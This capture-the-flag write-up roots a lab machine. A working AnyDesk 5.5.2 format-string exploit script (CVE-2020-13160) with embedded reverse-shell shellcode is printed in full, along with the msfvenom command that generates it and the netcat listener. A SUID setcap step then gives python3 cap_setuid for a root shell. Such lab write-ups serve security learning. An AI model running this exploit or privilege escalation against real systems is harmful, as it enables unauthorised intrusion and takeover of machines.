## Scenario

> Do your usual recon, go for some vulnerability research, and exploit this box already.
> 
> Also, don't forget the PrivEsc of course :)
> 
> Good luck & have fun!

Access via: `10.114.173.112`

> **Disclaimer:** The IP address above is used throughout this write-up; the target machine was redeployed partway through the session and received a new address, but has been normalised here for clarity.

## Enumeration

I started a full TCP port scan. 

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.114.173.112 -p- -T4

[sudo] password for —REDACTED—:
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 21:34 +0200
```

Since it was taking longer than I liked, I kicked off a quick scan of the default top 1,000 ports in the meantime.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.114.173.112

Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 21:32 +0200
Nmap scan report for 10.114.173.112
Host is up (0.035s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
7070/tcp open  realserver

Nmap done: 1 IP address (1 host up) scanned in 12.36 seconds
```

That turned up two open ports: 22 (SSH) and 7070, which Nmap's own port-to-service table guessed as `realserver`, a guess based purely on the port number rather than anything actually queried from the service. I then ran a version and script scan against just those two ports. 

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap -sV -sC 10.114.173.112 -p22,7070

Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 21:38 +0200
Nmap scan report for 10.114.173.112
Host is up (0.034s latency).

PORT     STATE SERVICE         VERSION
22/tcp   open  ssh             OpenSSH 7.6p1 Ubuntu 4ubuntu0.6 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 72:d7:25:34:e8:07:b7:d9:6f:ba:d6:98:1a:a3:17:db (RSA)
|   256 72:10:26:ce:5c:53:08:4b:61:83:f8:7a:d1:9e:9b:86 (ECDSA)
|_  256 d1:0e:6d:a8:4e:8e:20:ce:1f:00:32:c1:44:8d:fe:4e (ED25519)
7070/tcp open  ssl/realserver?
| ssl-cert: Subject: commonName=AnyDesk Client
| Not valid before: 2022-03-23T20:04:30
|_Not valid after:  2072-03-10T20:04:30
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 25.96 seconds
```

The `ssl-cert` script pulled back a certificate with `commonName=AnyDesk Client`, identifying port 7070 as **AnyDesk**. I searched the web for current AnyDesk vulnerabilities.

![An AI search overview lists CVE-2026-109390, a critical pre-authentication remote code execution vulnerability affecting recent AnyDesk versions for Linux.](./img/annie-anydesk-vulnerability-search.png)

CVE-2026-109390 came up as the headline result, a critical, unauthenticated remote code execution flaw. This room predates 2026 though, so I set that one aside as probably not the intended route.

By then the full port scan had finished in the background.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.114.173.112 -p-

Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 21:41 +0200
Stats: 0:00:00 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 0.38% done
Stats: 0:00:02 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 4.30% done; ETC: 21:42 (0:00:30 remaining)
Nmap scan report for 10.114.173.112
Host is up (0.036s latency).
Not shown: 65532 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
7070/tcp  open  realserver
43147/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 37.91 seconds
```

That turned up a third port, 43147, an unassigned port number with no standard service tied to it. A version and script scan against all three showed it closed by the time I checked.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.114.173.112 -p22,7070,43147 -sV -sC

Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 21:43 +0200
Nmap scan report for 10.114.173.112
Host is up (0.034s latency).

PORT      STATE  SERVICE         VERSION
22/tcp    open   ssh             OpenSSH 7.6p1 Ubuntu 4ubuntu0.6 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 72:d7:25:34:e8:07:b7:d9:6f:ba:d6:98:1a:a3:17:db (RSA)
|   256 72:10:26:ce:5c:53:08:4b:61:83:f8:7a:d1:9e:9b:86 (ECDSA)
|_  256 d1:0e:6d:a8:4e:8e:20:ce:1f:00:32:c1:44:8d:fe:4e (ED25519)
7070/tcp  open   ssl/realserver?
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=AnyDesk Client
| Not valid before: 2022-03-23T20:04:30
|_Not valid after:  2072-03-10T20:04:30
43147/tcp closed unknown
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 17.86 seconds
```

With 43147 closed and nothing else to chase there, I went back to the AnyDesk angle.

## Exploiting the AnyDesk Format String Vulnerability

I launched Metasploit and searched it for AnyDesk modules.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ msfconsole -q

[*] Starting persistent handler(s)...
msf > search anydesk

Matching Modules
================

   #  Full Name                                    Disclosure Date  Rank    Check  Name
   -  ---------                                    ---------------  ----    -----  ----
   0  exploit/linux/misc/cve_2020_13160_anydesk    2020-06-16       normal  Yes    AnyDesk GUI Format String Write
   1    \_ target: Anydesk 5.5.2 Ubuntu 20.04 x64  .                .       .      .
   2    \_ target: Anydesk 5.5.2 Ubuntu 18.04 x64  .                .       .      .


Interact with a module by name or index. For example info 2, use 2 or use exploit/linux/misc/cve_2020_13160_anydesk
After interacting with a module you can manually set a TARGET with set TARGET 'Anydesk 5.5.2 Ubuntu 18.04 x64'
```

This surfaced one module, for a different, older vulnerability than the one the overview had named: CVE-2020-13160, an AnyDesk GUI format string write bug. I selected it and reviewed its options.

```shell
msf exploit(linux/misc/cve_2020_13160_anydesk) > options

Module options (exploit/linux/misc/cve_2020_13160_anydesk):

   Name    Current Setting  Required  Description
   ----    ---------------  --------  -----------
   RHOSTS                   yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
   RPORT   50001            yes       The target port (UDP)


Payload options (linux/x64/meterpreter/reverse_tcp):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST  —REDACTED—  yes       The listen address (an interface may be specified)
   LPORT  4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Anydesk 5.5.2 Ubuntu 20.04 x64



View the full module info with the info, or info -d command.
```

**Breakdown:** the command lists the module's current configuration.

- `options` prints the module's required and currently set parameters, together with its payload and target settings

The module's default target port, 50001, is UDP, so I checked whether 50001 was actually reachable before setting anything else.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.114.173.112 -p50001 -sU

Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 21:47 +0200
Nmap scan report for 10.114.173.112
Host is up (0.040s latency).

PORT      STATE         SERVICE
50001/udp open|filtered unknown

Nmap done: 1 IP address (1 host up) scanned in 1.10 seconds
```

`open|filtered` just means a UDP probe got no reply at all, which can mean either an open port or one silently dropping the probe behind a filter. I took it as good enough to leave the port at its default and moved on, but running `check` against the module threw an error straight away.

```shell
msf exploit(linux/misc/cve_2020_13160_anydesk) > check

[-] Exploit failed: NameError undefined local variable or method `srvhost' for #<Msf::Modules::Exploit__Linux__Misc__Cve_2020_13160_anydesk::MetasploitModule:0x00007f82030c6408>
[-] 10.114.173.112:50001 - Check failed: The state could not be determined.
```

The error is a Ruby exception thrown from inside the module's own check code, on an undefined bare variable, rather than anything about the target or the options set against it. I looked at the module's advanced options in case something there explained it.

```shell
msf exploit(linux/misc/cve_2020_13160_anydesk) > advanced

Module advanced options (exploit/linux/misc/cve_2020_13160_anydesk):

   Name                    Current Setting  Required  Description
   ----                    ---------------  --------  -----------
   CHOST                                    no        The local client address
   CPORT                   50001            no        The local client port
   ContextInformationFile                   no        The information file that contains context information
   DisablePayloadHandler   false            no        Disable the handler code for the selected payload
   EnableContextEncoding   false            no        Use transient context when encoding payloads
   SRVHOST                 0.0.0.0          yes       The local host or network interface to listen on. This must be
                                                       an address on the local machine or 0.0.0.0 to listen on all a
                                                      ddresses.
   SRVPORT                 50001            yes       The local port to listen on.
   VERBOSE                 false            no        Enable detailed status messages
   WORKSPACE                                no        Specify the workspace for this module
   WfsDelay                10               no        Additional delay in seconds to wait for a session
—SNIP—   
```

Nothing there explained the error, so rather than fight the broken `check`/`exploit` path, I looked for a standalone proof-of-concept exploit instead.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ searchsploit anydesk

---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                                                                                                                            |  Path
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
AnyDesk 2.5.0 - Unquoted Service Path Privilege Escalation                                                                                                                                                | windows/local/40410.txt
AnyDesk 5.4.0 - Unquoted Service Path                                                                                                                                                                     | windows/local/47883.txt
AnyDesk 5.5.2 - Remote Code Execution (RCE)                                                                                                                                                                | linux/remote/49613.py
AnyDesk 7.0.15 - Unquoted Service Path                                                                                                                                                                     | windows/local/51968.txt
AnyDesk 9.0.1 - Unquoted Service Path                                                                                                                                                                     | windows/local/52258.txt
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
Papers: No Results
```

`linux/remote/49613.py`, a remote code execution exploit for AnyDesk 5.5.2, matched the target's platform. I confirmed that platform was in fact Linux by pinging the target and reading its TTL: 62, which fits a Linux default of 64 after a couple of hops.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ ping 10.114.173.112

PING 10.114.173.112 (10.114.173.112) 56(84) bytes of data.
64 bytes from 10.114.173.112: icmp_seq=1 ttl=62 time=34.8 ms
64 bytes from 10.114.173.112: icmp_seq=2 ttl=62 time=34.4 ms
^C
--- 10.114.173.112 ping statistics ---
3 packets transmitted, 2 received, 33.3333% packet loss, time 2003ms
rtt min/avg/max/mdev = 34.403/34.623/34.844/0.220 ms
```

I pulled the exploit's details and copied it into my working directory.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ searchsploit -x 49613

  Exploit: AnyDesk 5.5.2 - Remote Code Execution (RCE)
      URL: https://www.exploit-db.com/exploits/49613
     Path: /usr/share/exploitdb/exploits/linux/remote/49613.py
    Codes: CVE-2020-13160
 Verified: True
File Type: Python script, ASCII text executable
```

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ searchsploit -m 49613

  Exploit: AnyDesk 5.5.2 - Remote Code Execution (RCE)
      URL: https://www.exploit-db.com/exploits/49613
     Path: /usr/share/exploitdb/exploits/linux/remote/49613.py
    Codes: CVE-2020-13160
 Verified: True
File Type: Python script, ASCII text executable
Copied to: /home/—REDACTED—/49613.py
```

The CVE this standalone script targets, CVE-2020-13160, matched the broken Metasploit module exactly, so this was the same vulnerability by another route. This was the default script.

```python
#!/usr/bin/env python
import struct
import socket
import sys

ip = '192.168.x.x'
port = 50001

def gen_discover_packet(ad_id, os, hn, user, inf, func):
  d  = chr(0x3e)+chr(0xd1)+chr(0x1)
  d += struct.pack('>I', ad_id)
  d += struct.pack('>I', 0)
  d += chr(0x2)+chr(os)
  d += struct.pack('>I', len(hn)) + hn
  d += struct.pack('>I', len(user)) + user
  d += struct.pack('>I', 0)
  d += struct.pack('>I', len(inf)) + inf
  d += chr(0)
  d += struct.pack('>I', len(func)) + func
  d += chr(0x2)+chr(0xc3)+chr(0x51)
  return d

# msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.y.y LPORT=4444 -b "\x00\x25\x26" -f python -v shellcode
shellcode =  b""
shellcode += b"\x48\x31\xc9\x48\x81\xe9\xf6\xff\xff\xff\x48"
shellcode += b"\x8d\x05\xef\xff\xff\xff\x48\xbb\xcb\x46\x40"
shellcode += b"\x6c\xed\xa4\xe0\xfb\x48\x31\x58\x27\x48\x2d"
shellcode += b"\xf8\xff\xff\xff\xe2\xf4\xa1\x6f\x18\xf5\x87"
shellcode += b"\xa6\xbf\x91\xca\x18\x4f\x69\xa5\x33\xa8\x42"
shellcode += b"\xc9\x46\x41\xd1\x2d\x0c\x96\xf8\x9a\x0e\xc9"
shellcode += b"\x8a\x87\xb4\xba\x91\xe1\x1e\x4f\x69\x87\xa7"
shellcode += b"\xbe\xb3\x34\x88\x2a\x4d\xb5\xab\xe5\x8e\x3d"
shellcode += b"\x2c\x7b\x34\x74\xec\x5b\xd4\xa9\x2f\x2e\x43"
shellcode += b"\x9e\xcc\xe0\xa8\x83\xcf\xa7\x3e\xba\xec\x69"
shellcode += b"\x1d\xc4\x43\x40\x6c\xed\xa4\xe0\xfb"

print('sending payload ...')
p = gen_discover_packet(4919, 1, '\x85\xfe%1$*1$x%18x%165$ln'+shellcode, '\x85\xfe%18472249x%93$ln', 'ad', 'main')
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.sendto(p, (ip, port))
s.close()
print('reverse shell should connect within 5 seconds')
```

The ip and shellcode needs to be modified for our use case. I generated fresh shellcode for it with `msfvenom`, keeping the same bad-character list the script's own comment specified.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ msfvenom -p linux/x64/shell_reverse_tcp LHOST=—REDACTED— LPORT=4444 -b "\x00\x25\x26" -f python -v shellcode

[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x64 from the payload
Found 3 compatible encoders
Attempting to encode payload with 1 iterations of x64/xor
x64/xor succeeded with size 119 (iteration=0)
x64/xor chosen with final size 119
Payload size: 119 bytes
Final size of python file: 680 bytes
shellcode =  b""
shellcode += b"\x48\x31\xc9\x48\x81\xe9\xf6\xff\xff\xff\x48"
shellcode += b"\x8d\x05\xef\xff\xff\xff\x48\xbb\x89\x0d\xef"
shellcode += b"\x9f\x38\x3f\x38\xda\x48\x31\x58\x27\x48\x2d"
shellcode += b"\xf8\xff\xff\xff\xe2\xf4\xe3\x24\xb7\x06\x52"
shellcode += b"\x3d\x67\xb0\x88\x53\xe0\x9a\x70\xa8\x70\x63"
shellcode += b"\x8b\x0d\xfe\xc3\xf8\x97\xb2\x97\xd8\x45\x66"
shellcode += b"\x79\x52\x2f\x62\xb0\xa3\x55\xe0\x9a\x52\x3c"
shellcode += b"\x66\x92\x76\xc3\x85\xbe\x60\x30\x3d\xaf\x7f"
shellcode += b"\x67\xd4\xc7\xa1\x77\x83\xf5\xeb\x64\x81\xb0"
shellcode += b"\x4b\x57\x38\x89\xc1\x84\x08\xcd\x6f\x77\xb1"
shellcode += b"\x3c\x86\x08\xef\x9f\x38\x3f\x38\xda"
```

I dropped that block into the script in place of the original, pointed `ip` at the target, and double-checked the result.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ cat 49613.py

# Exploit Title: AnyDesk 5.5.2 - Remote Code Execution
# Date: 09/06/20
# Exploit Author: scryh
# Vendor Homepage: https://anydesk.com/en
# Version: 5.5.2
# Tested on: Linux
# Walkthrough: https://devel0pment.de/?p=1881

#!/usr/bin/env python
import struct
import socket
import sys

ip = '10.114.173.112'
port = 50001

def gen_discover_packet(ad_id, os, hn, user, inf, func):
  d  = chr(0x3e)+chr(0xd1)+chr(0x1)
  d += struct.pack('>I', ad_id)
  d += struct.pack('>I', 0)
  d += chr(0x2)+chr(os)
  d += struct.pack('>I', len(hn)) + hn
  d += struct.pack('>I', len(user)) + user
  d += struct.pack('>I', 0)
  d += struct.pack('>I', len(inf)) + inf
  d += chr(0)
  d += struct.pack('>I', len(func)) + func
  d += chr(0x2)+chr(0xc3)+chr(0x51)
  return d

# msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.y.y LPORT=4444 -b "\x00\x25\x26" -f python -v shellcode
shellcode =  b""
shellcode += b"\x48\x31\xc9\x48\x81\xe9\xf6\xff\xff\xff\x48"
shellcode += b"\x8d\x05\xef\xff\xff\xff\x48\xbb\x89\x0d\xef"
shellcode += b"\x9f\x38\x3f\x38\xda\x48\x31\x58\x27\x48\x2d"
shellcode += b"\xf8\xff\xff\xff\xe2\xf4\xe3\x24\xb7\x06\x52"
shellcode += b"\x3d\x67\xb0\x88\x53\xe0\x9a\x70\xa8\x70\x63"
shellcode += b"\x8b\x0d\xfe\xc3\xf8\x97\xb2\x97\xd8\x45\x66"
shellcode += b"\x79\x52\x2f\x62\xb0\xa3\x55\xe0\x9a\x52\x3c"
shellcode += b"\x66\x92\x76\xc3\x85\xbe\x60\x30\x3d\xaf\x7f"
shellcode += b"\x67\xd4\xc7\xa1\x77\x83\xf5\xeb\x64\x81\xb0"
shellcode += b"\x4b\x57\x38\x89\xc1\x84\x08\xcd\x6f\x77\xb1"
shellcode += b"\x3c\x86\x08\xef\x9f\x38\x3f\x38\xda"

print('sending payload ...')
p = gen_discover_packet(4919, 1, '\x85\xfe%1$*1$x%18x%165$ln'+shellcode, '\x85\xfe%18472249x%93$ln', 'ad', 'main')
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.sendto(p, (ip, port))
s.close()
print('reverse shell should connect within 5 seconds')
```

With the listener and the edited script in place, I ran it.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 4444

listening on [any] 4444 ...
```

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ python2 49613.py

sending payload ...
reverse shell should connect within 5 seconds
```

My first few attempts ended with no connection back. After trying and failing to uncover what was going wrong, I decided to redeploy the target and see whether it was a problem with the instance. 

The first attempt against the new instance still didn't connect. I then caught the callback with Metasploit's `multi/handler` module instead of netcat, and that worked. After closing that handler and trying netcat again, the same script connected that time too. At the time of writing this writeup, I'm still unsure what made the difference between the attempts that worked and the ones that didn't—whether it really came down to a faulty instance or something else. 

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 4444

listening on [any] 4444 ...
connect to [—REDACTED—] from (UNKNOWN) [10.114.173.112] 47774
whoami

annie
```

I checked which Python interpreter was available and then upgraded the shell to a full TTY.

```shell
which python
which python3

/usr/bin/python3

python3 -c 'import pty;pty.spawn("/bin/bash")'

To run a command as administrator (user "root"), use "sudo <command>".
See "man sudo_root" for details.

annie@desktop:/home/annie$ ^Z
zsh: suspended  nc -lvnp 4444

┌──(—REDACTED—㉿kali)-[~]
└─$ stty raw -echo; fg

[1]  + continued  nc -lvnp 4444

annie@desktop:/home/annie$ export TERM=xterm-256color
annie@desktop:/home/annie$ stty rows 52 cols 236
```

With a proper shell, I listed the home directory and read the flag.

```shell
annie@desktop:/home/annie$ ls

Desktop  Documents  Downloads  Music  Pictures  Public  Templates  Videos  user.txt

annie@desktop:/home/annie$ cat user.txt

—REDACTED—
```

### Question — What is user.txt?

**Answer:** `—REDACTED—`

## Privilege Escalation via `setcap`

Now, privesc. `sudo -l` asked for a password I didn't have, there was nothing in the crontab, and the environment was practically empty.

```shell
annie@desktop:/home/annie$ env

LS_COLORS=
LESSCLOSE=/usr/bin/lesspipe %s %s
PWD=/home/annie
TERM=xterm-256color
SHLVL=1
LESSOPEN=| /usr/bin/lesspipe %s
_=/usr/bin/env
```

I searched for interesting SUID binaries next.

```shell
annie@desktop:/home/annie$ find / -perm -04000 -type f -ls 2>/dev/null

   131142     12 -rwsr-xr-x   1 root     root        10232 Nov 16  2017 /sbin/setcap
   655379     44 -rwsr-xr-x   1 root     root        43088 Sep 16  2020 /bin/mount
   655430     64 -rwsr-xr-x   1 root     root        64424 Jun 28  2019 /bin/ping
   655397     44 -rwsr-xr-x   1 root     root        44664 Jan 25  2022 /bin/su
   655514     32 -rwsr-xr-x   1 root     root        30800 Aug 11  2016 /bin/fusermount
   655423     28 -rwsr-xr-x   1 root     root        26696 Sep 16  2020 /bin/umount
   803938    372 -rwsr-xr--   1 root     dip        378600 Jul 23  2020 /usr/sbin/pppd
   786802     12 -rwsr-xr-x   1 root     root        10232 Mar 27  2017 /usr/lib/eject/dmcrypt-get-device
   804179    428 -rwsr-xr-x   1 root     root       436552 Mar  2  2020 /usr/lib/openssh/ssh-keysign
   138895     16 -rwsr-xr-x   1 root     root        14328 Jan 12  2022 /usr/lib/policykit-1/polkit-agent-helper-1
   138962     12 -rwsr-sr-x   1 root     root        10232 Dec 14  2021 /usr/lib/xorg/Xorg.wrap
   799962     44 -rwsr-xr--   1 root     messagebus    42992 Jun 11  2020 /usr/lib/dbus-1.0/dbus-daemon-launch-helper
   803534     24 -rwsr-xr-x   1 root     root          22528 Jun 28  2019 /usr/bin/arping
   788281     40 -rwsr-xr-x   1 root     root          40344 Jan 25  2022 /usr/bin/newgrp
   799147    148 -rwsr-xr-x   1 root     root         149080 Jan 19  2021 /usr/bin/sudo
   799099     20 -rwsr-xr-x   1 root     root          18448 Jun 28  2019 /usr/bin/traceroute6.iputils
   787313     76 -rwsr-xr-x   1 root     root          76496 Jan 25  2022 /usr/bin/chfn
   787330     76 -rwsr-xr-x   1 root     root          75824 Jan 25  2022 /usr/bin/gpasswd
   787328     44 -rwsr-xr-x   1 root     root          44528 Jan 25  2022 /usr/bin/chsh
   787331     60 -rwsr-xr-x   1 root     root          59640 Jan 25  2022 /usr/bin/passwd
   801215     24 -rwsr-xr-x   1 root     root          22520 Jan 12  2022 /usr/bin/pkexec
```

`/sbin/setcap` stood out. I looked it up on GTFOBins and confirmed it's listed as a way to escalate privileges when it carries the SUID bit, since it lets its caller assign Linux capabilities to any executable.

![The GTFOBins entry for setcap shows that a SUID setcap binary can assign capabilities to another executable for privilege escalation.](./img/annie-gtfobins-setcap-suid.png)

The idea was to assign a dangerous capability to a copy of Python. First, though, I checked whether anything already had an interesting capability set.

```shell
annie@desktop:/home/annie$ getcap -r / 2>/dev/null

/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/bin/gnome-keyring-daemon = cap_ipc_lock+ep
```

Nothing there was useful, so I had to set a capability myself. I copied Python 3 into my own directory, since `setcap` needs to be able to write to the target file.

```shell
annie@desktop:/home/annie$ cp /usr/bin/python3 .

annie@desktop:/home/annie$ ls -l python3

-rwxr-xr-x 1 annie annie 4526456 Dec  8 12:36 python3

annie@desktop:/home/annie$ setcap cap_setuid+ep ./python3

annie@desktop:/home/annie$ getcap -r ./ 2>/dev/null

./python3 = cap_setuid+ep
```

GTFOBins' entry for Python lists the exact command to run once a Python binary holds that capability.

![The GTFOBins entry for python shows the command to spawn a root shell when the binary holds the cap_setuid capability.](./img/annie-gtfobins-python-capabilities.png)

```shell
annie@desktop:/home/annie$ ./python3 -c 'import os; os.setuid(0); os.execl("/bin/sh", "sh")'

# whoami

root
```

Dropped into root, I navigated to the root directory for the root flag. 

```shell
# cd /root

# ls

THM-Voucher.txt  root.txt
```

`THM-Voucher.txt` turned out to be a code for whoever cleared the room first, redeemable for a month of THM subscription; since the room is years old, that one didn't concern me.

```shell
# cat root.txt

—REDACTED—
```

### Question — What is root.txt?

**Answer:** `—REDACTED—`